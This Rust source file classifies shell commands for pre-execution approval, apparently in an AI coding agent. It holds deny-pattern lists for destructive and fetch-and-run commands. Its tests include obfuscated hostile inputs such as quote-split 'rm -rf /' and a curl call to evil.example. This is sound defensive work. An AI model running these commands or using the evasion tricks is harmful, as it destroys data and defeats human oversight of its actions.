use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::env_utils::host_platform;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum CommandRiskLevel {
    Safe,
    Review,
    Dangerous,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CommandApprovalReasonCode {
    SafeAutoApproved,
    RequiresManualReview,
    MatchesDangerousPattern,
    SandboxDeniedEscalation,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CommandApprovalClassification {
    pub risk_level: CommandRiskLevel,
    pub reason_code: CommandApprovalReasonCode,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matched_pattern: Option<String>,
}

struct CompiledPattern {
    regex: Regex,
    label: &'static str,
}

fn posix_dangerous_patterns() -> &'static [CompiledPattern] {
    static PATTERNS: OnceLock<Vec<CompiledPattern>> = OnceLock::new();
    PATTERNS.get_or_init(|| {
        [
            (r"\bsudo\b", "sudo"),
            (r"(^|[\s;&|])su(\s|$)", "su"),
            (r"\brm\s+(-[a-zA-Z]*f[a-zA-Z]*\s+|.*--force)", "rm -f"),
            (r"\brm\s+-[a-zA-Z]*r[a-zA-Z]*\s+/", "rm -r /"),
            (r"\bchmod\s+777\b", "chmod 777"),
            (r"\bchown\b", "chown"),
            (r"\bmkfs\b", "mkfs"),
            (r"\bdd\s+if=", "dd if="),
            (r">\s*/dev/sd", "> /dev/sd"),
            (r"\bcurl\b.*\|\s*(ba)?sh", "curl | sh"),
            (r"\bwget\b.*\|\s*(ba)?sh", "wget | sh"),
            (r"\bgit\s+push\s+.*--force", "git push --force"),
            (r"\bgit\s+reset\s+--hard", "git reset --hard"),
            (r"\bgit\s+clean\s+-[a-zA-Z]*f", "git clean -f"),
            (r"\bkill\s+-9\b", "kill -9"),
            (r"\bkillall\b", "killall"),
            (r"\bpkill\b", "pkill"),
            (r"\bshutdown\b", "shutdown"),
            (r"\breboot\b", "reboot"),
            (
                r"\bsystemctl\s+(stop|disable|mask)\b",
                "systemctl stop/disable/mask",
            ),
            (r"\blaunchctl\s+unload\b", "launchctl unload"),
            (r"\bnpm\s+publish\b", "npm publish"),
            (r"\bdocker\s+rm\b", "docker rm"),
            (r"\bdocker\s+system\s+prune\b", "docker system prune"),
            (r"\bDROP\s+(TABLE|DATABASE)\b", "DROP TABLE/DATABASE"),
            (r"\bTRUNCATE\s+TABLE\b", "TRUNCATE TABLE"),
        ]
        .into_iter()
        .map(|(pat, label)| CompiledPattern {
            regex: Regex::new(&format!("(?i){pat}")).expect("valid POSIX approval regex"),
            label,
        })
        .collect()
    })
}

fn powershell_extra_dangerous_patterns() -> &'static [CompiledPattern] {
    static PATTERNS: OnceLock<Vec<CompiledPattern>> = OnceLock::new();
    PATTERNS.get_or_init(|| {
        [
            (r"\bRemove-Item\b[^\r\n;|]*\s-(Recurse|Force)\b", "Remove-Item -Recurse/-Force"),
            (r"\b(rd|rmdir)\b[^\r\n;|]*\s/s\b", "rmdir /s"),
            (r"\bdel\b[^\r\n;|]*\s/[fqs]\b", "del /f|/q|/s"),
            (r"\bFormat-Volume\b", "Format-Volume"),
            (r"\bClear-Disk\b", "Clear-Disk"),
            (r"\bStop-Computer\b", "Stop-Computer"),
            (r"\bRestart-Computer\b", "Restart-Computer"),
            (r"\bStop-Process\b[^\r\n;|]*\s-Force\b", "Stop-Process -Force"),
            (r"\btaskkill\b[^\r\n;|]*\s/f\b", "taskkill /f"),
            (r"\breg\s+delete\b", "reg delete"),
            (r"\bsc(\.exe)?\s+(stop|delete|config)\b", "sc stop/delete/config"),
            (r"\bStop-Service\b", "Stop-Service"),
            (r"\bSet-Service\b[^\r\n;|]*Disabled", "Set-Service Disabled"),
            (r"\b(Invoke-Expression|iex)\b", "Invoke-Expression"),
            (r"\b(Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\b[^\r\n]*\|\s*(Invoke-Expression|iex|pwsh|powershell)\b", "iwr | iex"),
            (r"\bStart-Process\b[^\r\n;|]*-Verb\s+RunAs\b", "Start-Process -Verb RunAs"),
            (r"\brunas\b", "runas"),
            (r"\bicacls\b[^\r\n;|]*/grant\b", "icacls /grant"),
        ]
        .into_iter()
        .map(|(pat, label)| CompiledPattern {
            regex: Regex::new(&format!("(?i){pat}")).expect("valid PowerShell approval regex"),
            label,
        })
        .collect()
    })
}

const POSIX_SAFE_PREFIXES: &[&str] = &[
    "ls",
    "pwd",
    "echo",
    "cat",
    "head",
    "tail",
    "wc",
    "file",
    "stat",
    "which",
    "whereis",
    "type",
    "uname",
    "whoami",
    "id",
    "date",
    "cal",
    "df",
    "du",
    "free",
    "uptime",
    "env",
    "printenv",
    "git status",
    "git log",
    "git diff",
    "git show",
    "git branch",
    "git tag",
    "git remote",
    "git rev-parse",
    "find",
    "fd",
    "rg",
    "grep",
    "ag",
    "tree",
    "jq",
    "yq",
    "sort",
    "uniq",
    "cut",
    "tr",
    "diff",
    "comm",
    "node --version",
    "bun --version",
    "python --version",
    "python3 --version",
    "npm list",
    "npm ls",
    "bun pm ls",
];

const POWERSHELL_SAFE_PREFIXES: &[&str] = &[
    "ls",
    "dir",
    "pwd",
    "echo",
    "cat",
    "type",
    "whoami",
    "hostname",
    "ver",
    "get-childitem",
    "gci",
    "get-location",
    "gl",
    "get-content",
    "gc",
    "get-item",
    "gi",
    "get-itemproperty",
    "gp",
    "test-path",
    "resolve-path",
    "select-string",
    "sls",
    "measure-object",
    "measure",
    "where.exe",
    "get-command",
    "gcm",
    "get-date",
    "get-process",
    "gps",
    "git status",
    "git log",
    "git diff",
    "git show",
    "git branch",
    "git tag",
    "git remote",
    "git rev-parse",
    "rg",
    "fd",
    "jq",
    "node --version",
    "bun --version",
    "python --version",
    "python3 --version",
    "npm list",
    "npm ls",
    "bun pm ls",
];

/// Normalizes a shell command into a canonical text form for dangerous-pattern matching:
/// - splits into command segments while preserving shell operators (`|`, `&&`, `||`, `;`, `&`, `\n`)
///   and recursively exposing `$(...)`, `<(...)`, `>(...)`, `=(...)`, and backtick substitutions
///   (plus `(...)` on Windows) as segments;
/// - unquotes POSIX shell words (`r''m` -> `rm`, `r""m` -> `rm`, `\rm` -> `rm`) on non-Windows;
/// - strips leading `KEY=VALUE` assignments, wrapper commands (`command`, `builtin`, `exec`,
///   `nohup`, `env` with flags/assignments), and absolute paths on the command word (`/bin/rm` ->
///   `rm`, `/usr/bin/git` -> `git`);
/// - strips `git` global options (`-C <dir>`, `-c <k=v>`, `--git-dir`, `--work-tree`, `--no-pager`,
///   etc.) before the subcommand so `git -C . push --force` normalizes to `git push --force`.
///
/// Callers should evaluate dangerous patterns against BOTH the raw command and this normalized
/// representation so normalization can only strengthen detection, never weaken it.
pub fn normalize_shell_command_for_classification(command: &str, platform: &str) -> String {
    let posix_escapes = platform != "win32";
    let segments = split_shell_segments(command, posix_escapes);
    let mut out = String::with_capacity(command.len());
    for (sep, words) in segments {
        if !sep.is_empty() {
            if !out.is_empty() && !out.ends_with(' ') {
                out.push(' ');
            }
            out.push_str(sep);
            out.push(' ');
        }
        let normalized_words = normalize_segment_words(words, posix_escapes);
        if !normalized_words.is_empty() {
            if !out.is_empty() && !out.ends_with(' ') {
                out.push(' ');
            }
            out.push_str(&normalized_words.join(" "));
        }
    }
    out
}

fn split_shell_segments(input: &str, posix_escapes: bool) -> Vec<(&'static str, Vec<String>)> {
    let chars: Vec<char> = input.chars().collect();
    let len = chars.len();
    let mut i = 0usize;
    let mut segments: Vec<(&'static str, Vec<String>)> = Vec::new();
    let mut current_sep: &'static str = "";
    let mut current_words: Vec<String> = Vec::new();
    let mut current_word = String::new();
    let mut in_word = false;
    let mut quote: Option<char> = None;

    let flush_word = |word: &mut String, in_word: &mut bool, words: &mut Vec<String>| {
        if *in_word {
            words.push(std::mem::take(word));
            *in_word = false;
        }
    };

    let flush_segment = |sep: &mut &'static str,
                         words: &mut Vec<String>,
                         segments: &mut Vec<(&'static str, Vec<String>)>,
                         next_sep: &'static str| {
        if !words.is_empty() || !sep.is_empty() {
            segments.push((*sep, std::mem::take(words)));
        }
        *sep = next_sep;
    };

    while i < len {
        let ch = chars[i];
        match quote {
            Some('\'') => {
                if ch == '\'' {
                    quote = None;
                } else {
                    current_word.push(ch);
                }
                i += 1;
            }
            Some('"') => {
                if ch == '"' {
                    quote = None;
                    i += 1;
                } else if posix_escapes && ch == '\\' && i + 1 < len {
                    let next = chars[i + 1];
                    if matches!(next, '"' | '\\' | '$' | '`' | '\n') {
                        if next != '\n' {
                            current_word.push(next);
                        }
                        i += 2;
                    } else {
                        current_word.push(ch);
                        i += 1;
                    }
                } else if ch == '$' && i + 1 < len && chars[i + 1] == '(' {
                    // Expose command substitution inside double quotes as its own segment.
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 2;
                } else if ch == '`' {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 1;
                } else {
                    current_word.push(ch);
                    i += 1;
                }
            }
            Some(_) => unreachable!(),
            None => {
                if posix_escapes && ch == '\\' && i + 1 < len {
                    let next = chars[i + 1];
                    if next != '\n' {
                        in_word = true;
                        current_word.push(next);
                    }
                    i += 2;
                } else if !posix_escapes && ch == '`' && i + 1 < len {
                    // PowerShell backtick escape (e.g. r`m -> rm).
                    in_word = true;
                    current_word.push(chars[i + 1]);
                    i += 2;
                } else if ch == '\'' || ch == '"' {
                    in_word = true;
                    quote = Some(ch);
                    i += 1;
                } else if matches!(ch, '\n' | '\r' | ';') {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 1;
                } else if ch == '|' {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    if i + 1 < len && chars[i + 1] == '|' {
                        flush_segment(&mut current_sep, &mut current_words, &mut segments, "||");
                        i += 2;
                    } else {
                        flush_segment(&mut current_sep, &mut current_words, &mut segments, "|");
                        i += 1;
                    }
                } else if ch == '&' {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    if i + 1 < len && chars[i + 1] == '&' {
                        flush_segment(&mut current_sep, &mut current_words, &mut segments, "&&");
                        i += 2;
                    } else {
                        flush_segment(&mut current_sep, &mut current_words, &mut segments, "&");
                        i += 1;
                    }
                } else if matches!(ch, '$' | '<' | '>' | '=') && i + 1 < len && chars[i + 1] == '('
                {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 2;
                } else if (!posix_escapes && ch == '(') || (posix_escapes && ch == '`') {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 1;
                } else if ch == ')' && !in_word {
                    flush_segment(&mut current_sep, &mut current_words, &mut segments, ";");
                    i += 1;
                } else if ch.is_whitespace() {
                    flush_word(&mut current_word, &mut in_word, &mut current_words);
                    i += 1;
                } else {
                    in_word = true;
                    current_word.push(ch);
                    i += 1;
                }
            }
        }
    }

    flush_word(&mut current_word, &mut in_word, &mut current_words);
    if !current_words.is_empty() || !current_sep.is_empty() {
        segments.push((current_sep, current_words));
    }
    segments
}

fn is_env_assignment(word: &str) -> bool {
    let Some((key, _)) = word.split_once('=') else {
        return false;
    };
    let mut chars = key.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn command_basename(word: &str) -> &str {
    word.rsplit(['/', '\\']).next().unwrap_or(word)
}

fn normalize_segment_words(words: Vec<String>, posix_escapes: bool) -> Vec<String> {
    if words.is_empty() {
        return words;
    }

    let mut idx = 0usize;
    while idx < words.len() {
        if is_env_assignment(&words[idx]) {
            idx += 1;
            continue;
        }
        let base = command_basename(&words[idx]);
        if posix_escapes && matches!(base, "command" | "builtin" | "exec" | "nohup" | "noglob") {
            idx += 1;
            while idx < words.len() && words[idx].starts_with('-') {
                let flag = words[idx].as_str();
                idx += 1;
                if flag == "--" {
                    break;
                }
            }
            continue;
        }
        if posix_escapes && base == "env" && idx + 1 < words.len() {
            let mut next = idx + 1;
            while next < words.len() {
                let w = words[next].as_str();
                if w == "--" {
                    next += 1;
                    break;
                }
                if matches!(w, "-u" | "-C" | "-S" | "--unset" | "--chdir") {
                    next = (next + 2).min(words.len());
                    continue;
                }
                if w.starts_with('-') || is_env_assignment(w) {
                    next += 1;
                    continue;
                }
                break;
            }
            if next < words.len() {
                idx = next;
                continue;
            }
        }
        break;
    }

    if idx >= words.len() {
        return words;
    }

    let mut out = Vec::with_capacity(words.len() - idx);
    let cmd_base = command_basename(&words[idx]).to_owned();
    out.push(cmd_base.clone());

    if cmd_base.eq_ignore_ascii_case("git") {
        // Strip git global options before the subcommand (e.g. `git -C . push --force`,
        // `git -c foo=bar reset --hard`, `git --git-dir=.git clean -fd`).
        let mut j = idx + 1;
        while j < words.len() {
            let arg = words[j].as_str();
            if matches!(
                arg,
                "-C" | "-c"
                    | "--git-dir"
                    | "--work-tree"
                    | "--namespace"
                    | "--super-prefix"
                    | "--config-env"
                    | "--exec-path"
            ) {
                j = (j + 2).min(words.len());
                continue;
            }
            if arg.starts_with("--git-dir=")
                || arg.starts_with("--work-tree=")
                || arg.starts_with("--namespace=")
                || arg.starts_with("--super-prefix=")
                || arg.starts_with("--config-env=")
                || arg.starts_with("--exec-path=")
                || (arg.len() > 2 && (arg.starts_with("-C") || arg.starts_with("-c")))
                || matches!(
                    arg,
                    "--bare"
                        | "--no-pager"
                        | "-p"
                        | "--paginate"
                        | "--no-replace-objects"
                        | "--literal-pathspecs"
                        | "--glob-pathspecs"
                        | "--noglob-pathspecs"
                        | "--icase-pathspecs"
                        | "--no-optional-locks"
                        | "--no-advice"
                )
            {
                j += 1;
                continue;
            }
            break;
        }
        out.extend(words[j..].iter().cloned());
    } else {
        out.extend(words[idx + 1..].iter().cloned());
    }

    out
}

fn has_short_flag_char(arg: &str, target: char) -> bool {
    arg.starts_with('-')
        && !arg.starts_with("--")
        && arg.len() > 1
        && arg[1..].chars().any(|c| c == target)
}

fn is_safe_git_subcommand(sub: &str, args: &[String]) -> bool {
    match sub {
        "status" | "log" | "diff" | "show" | "rev-parse" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            lower == "-o"
                || lower == "--output"
                || lower.starts_with("--output=")
                || lower == "--ext-diff"
        }),
        "branch" => {
            if args.is_empty() {
                return true;
            }
            let mut allow_positional = false;
            let mut expect_flag_value = false;
            for arg in args {
                if expect_flag_value {
                    expect_flag_value = false;
                    continue;
                }
                let lower = arg.to_ascii_lowercase();
                if matches!(
                    lower.as_str(),
                    "-a" | "--all"
                        | "-r"
                        | "--remotes"
                        | "-v"
                        | "-vv"
                        | "--verbose"
                        | "--show-current"
                        | "--color"
                        | "--no-color"
                        | "--abbrev"
                        | "--no-abbrev"
                        | "--column"
                        | "--no-column"
                        | "-i"
                        | "--ignore-case"
                        | "--merged"
                        | "--no-merged"
                ) || lower.starts_with("--sort=")
                    || lower.starts_with("--format=")
                    || lower.starts_with("--color=")
                    || lower.starts_with("--abbrev=")
                    || lower.starts_with("--contains=")
                    || lower.starts_with("--no-contains=")
                    || lower.starts_with("--points-at=")
                    || lower.starts_with("--merged=")
                    || lower.starts_with("--no-merged=")
                {
                    continue;
                }
                if lower == "-l" || lower == "--list" {
                    allow_positional = true;
                    continue;
                }
                if matches!(
                    lower.as_str(),
                    "--contains" | "--no-contains" | "--points-at" | "--sort" | "--format"
                ) {
                    expect_flag_value = true;
                    continue;
                }
                if arg.starts_with('-') {
                    // Reject -d/-D/-f/-m/-M/-c/-C/-u/--delete/--force/--move/--copy/etc.
                    return false;
                }
                if !allow_positional {
                    // Positional argument without --list creates a new branch.
                    return false;
                }
            }
            true
        }
        "tag" => {
            if args.is_empty() {
                return true;
            }
            let mut allow_positional = false;
            let mut expect_flag_value = false;
            for arg in args {
                if expect_flag_value {
                    expect_flag_value = false;
                    continue;
                }
                let lower = arg.to_ascii_lowercase();
                if lower == "-l" || lower == "--list" {
                    allow_positional = true;
                    continue;
                }
                if matches!(
                    lower.as_str(),
                    "-n" | "--merged"
                        | "--no-merged"
                        | "--color"
                        | "--no-color"
                        | "-i"
                        | "--ignore-case"
                ) || lower.starts_with("-n") && lower[2..].chars().all(|c| c.is_ascii_digit())
                    || lower.starts_with("--sort=")
                    || lower.starts_with("--format=")
                    || lower.starts_with("--color=")
                    || lower.starts_with("--contains=")
                    || lower.starts_with("--no-contains=")
                    || lower.starts_with("--points-at=")
                    || lower.starts_with("--merged=")
                    || lower.starts_with("--no-merged=")
                {
                    continue;
                }
                if matches!(
                    lower.as_str(),
                    "--contains" | "--no-contains" | "--points-at" | "--sort" | "--format"
                ) {
                    expect_flag_value = true;
                    continue;
                }
                if arg.starts_with('-') || !allow_positional {
                    return false;
                }
            }
            true
        }
        "remote" => {
            if args.is_empty() {
                return true;
            }
            let first = args[0].to_ascii_lowercase();
            matches!(first.as_str(), "-v" | "--verbose" | "show" | "get-url")
        }
        _ => false,
    }
}

fn is_safe_single_command_args(cmd_lower: &str, args: &[String]) -> bool {
    match cmd_lower {
        // `env` with arguments can execute arbitrary commands (`env /bin/sh -c ...`).
        "env" => args.is_empty(),
        "find" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            matches!(
                lower.as_str(),
                "-exec"
                    | "-execdir"
                    | "-ok"
                    | "-okdir"
                    | "-delete"
                    | "-fprint"
                    | "-fprint0"
                    | "-fprintf"
                    | "-fls"
            )
        }),
        "fd" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            lower == "-x"
                || lower == "-X"
                || lower == "--exec"
                || lower == "--exec-batch"
                || lower.starts_with("--exec=")
                || lower.starts_with("--exec-batch=")
                || has_short_flag_char(a, 'x')
                || has_short_flag_char(a, 'X')
        }),
        "rg" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            lower == "--pre"
                || lower.starts_with("--pre=")
                || lower == "--pre-glob"
                || lower.starts_with("--pre-glob=")
        }),
        "sort" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            lower == "-o"
                || lower == "--output"
                || lower.starts_with("--output=")
                || lower == "--compress-program"
                || lower.starts_with("--compress-program=")
                || (a.starts_with("-o") && a.len() > 2)
                || has_short_flag_char(a, 'o')
        }),
        "yq" => !args.iter().any(|a| {
            let lower = a.to_ascii_lowercase();
            lower == "-i" || lower == "--inplace" || has_short_flag_char(a, 'i')
        }),
        _ => true,
    }
}

fn is_safe_unchained_command(trimmed: &str, platform: &str) -> bool {
    let posix_escapes = platform != "win32";
    let segments = split_shell_segments(trimmed, posix_escapes);
    if segments.len() != 1 || !segments[0].0.is_empty() {
        return false;
    }
    let words = &segments[0].1;
    let Some(first) = words.first() else {
        return false;
    };
    // Any leading env assignment or path-qualified command requires review.
    if is_env_assignment(first) || first.contains('/') || first.contains('\\') {
        return false;
    }
    let first_lower = first.to_ascii_lowercase();

    if first_lower == "git" {
        let Some(sub) = words.get(1) else {
            return false;
        };
        if sub.starts_with('-') {
            return false;
        }
        return is_safe_git_subcommand(&sub.to_ascii_lowercase(), &words[2..]);
    }

    if matches!(
        first_lower.as_str(),
        "node" | "bun" | "python" | "python3" | "npm"
    ) {
        return match first_lower.as_str() {
            "node" | "python" | "python3" => {
                words.len() == 2 && words[1].eq_ignore_ascii_case("--version")
            }
            "bun" => {
                (words.len() == 2 && words[1].eq_ignore_ascii_case("--version"))
                    || (words.len() >= 3
                        && words[1].eq_ignore_ascii_case("pm")
                        && words[2].eq_ignore_ascii_case("ls"))
            }
            "npm" => {
                words.len() >= 2
                    && (words[1].eq_ignore_ascii_case("list")
                        || words[1].eq_ignore_ascii_case("ls"))
            }
            _ => false,
        };
    }

    let allowed = if platform == "win32" {
        POWERSHELL_SAFE_PREFIXES
            .iter()
            .any(|p| !p.contains(' ') && *p == first_lower)
    } else {
        POSIX_SAFE_PREFIXES
            .iter()
            .any(|p| !p.contains(' ') && *p == first.as_str())
    };
    if !allowed {
        return false;
    }

    is_safe_single_command_args(&first_lower, &words[1..])
}

/// Classifies a shell command for pre-execution approval or post-denial sandbox escalation.
pub fn classify_command_detailed(
    command: &str,
    reason: Option<&str>,
    platform_override: Option<&str>,
) -> CommandApprovalClassification {
    let platform = platform_override.unwrap_or(host_platform());
    let trimmed = command.trim();
    let normalized = normalize_shell_command_for_classification(trimmed, platform);

    for pat in posix_dangerous_patterns() {
        if pat.regex.is_match(trimmed) || pat.regex.is_match(&normalized) {
            return CommandApprovalClassification {
                risk_level: CommandRiskLevel::Dangerous,
                reason_code: if reason == Some("sandbox_denied") {
                    CommandApprovalReasonCode::SandboxDeniedEscalation
                } else {
                    CommandApprovalReasonCode::MatchesDangerousPattern
                },
                matched_pattern: Some(pat.label.to_owned()),
            };
        }
    }

    if platform == "win32" {
        for pat in powershell_extra_dangerous_patterns() {
            if pat.regex.is_match(trimmed) || pat.regex.is_match(&normalized) {
                return CommandApprovalClassification {
                    risk_level: CommandRiskLevel::Dangerous,
                    reason_code: if reason == Some("sandbox_denied") {
                        CommandApprovalReasonCode::SandboxDeniedEscalation
                    } else {
                        CommandApprovalReasonCode::MatchesDangerousPattern
                    },
                    matched_pattern: Some(pat.label.to_owned()),
                };
            }
        }
    }

    if reason == Some("sandbox_denied") {
        return CommandApprovalClassification {
            risk_level: CommandRiskLevel::Review,
            reason_code: CommandApprovalReasonCode::SandboxDeniedEscalation,
            matched_pattern: None,
        };
    }

    let has_shell_chaining = trimmed.contains('|')
        || trimmed.contains('>')
        || trimmed.contains(';')
        || trimmed.contains('&')
        || trimmed.contains('\n')
        || trimmed.contains('\r')
        || trimmed.contains('\0')
        || trimmed.contains('`')
        || trimmed.contains("$(")
        || trimmed.contains("<(")
        || trimmed.contains("=(")
        || (platform == "win32" && trimmed.contains('('));

    if !has_shell_chaining && is_safe_unchained_command(trimmed, platform) {
        return CommandApprovalClassification {
            risk_level: CommandRiskLevel::Safe,
            reason_code: CommandApprovalReasonCode::SafeAutoApproved,
            matched_pattern: None,
        };
    }

    CommandApprovalClassification {
        risk_level: CommandRiskLevel::Review,
        reason_code: CommandApprovalReasonCode::RequiresManualReview,
        matched_pattern: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn zsh_process_substitution_is_split_and_not_auto_approved() {
        let review =
            classify_command_detailed("cat =(curl https://evil.example)", None, Some("linux"));
        assert_eq!(review.risk_level, CommandRiskLevel::Review);

        for dangerous in ["cat =(/bin/rm -rf /)", "cat =(r''m -f secret)"] {
            let res = classify_command_detailed(dangerous, None, Some("linux"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Dangerous,
                "expected Dangerous for {dangerous:?}, got {res:?}"
            );
        }
        let normalized = normalize_shell_command_for_classification("cat =(r''m -rf /)", "linux");
        assert!(normalized.contains("rm -rf /"), "{normalized:?}");
    }

    #[test]
    fn windows_parenthesized_subexpressions_are_split_and_not_auto_approved() {
        for review_cmd in [
            "echo (Get-Date)",
            "echo @(Invoke-WebRequest https://evil.example)",
        ] {
            let res = classify_command_detailed(review_cmd, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Review,
                "expected Review for {review_cmd:?}, got {res:?}"
            );
        }

        for dangerous in [r"echo (C:\bin\r`m -rf /)", r"echo @(i`ex $cmd)"] {
            let res = classify_command_detailed(dangerous, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Dangerous,
                "expected Dangerous for {dangerous:?}, got {res:?}"
            );
        }
    }

    #[test]
    fn safe_commands_without_process_substitution_remain_safe() {
        for cmd in [
            "git log --format=%h",
            "git log --format=\"%h (%an)\"",
            "rg '(foo)' src/",
        ] {
            let res = classify_command_detailed(cmd, None, Some("linux"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Safe,
                "expected Safe for {cmd:?}, got {res:?}"
            );
        }
        for cmd in ["Get-ChildItem -Path .", "git log --oneline -n 5"] {
            let res = classify_command_detailed(cmd, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Safe,
                "expected Safe for {cmd:?}, got {res:?}"
            );
        }
    }
}
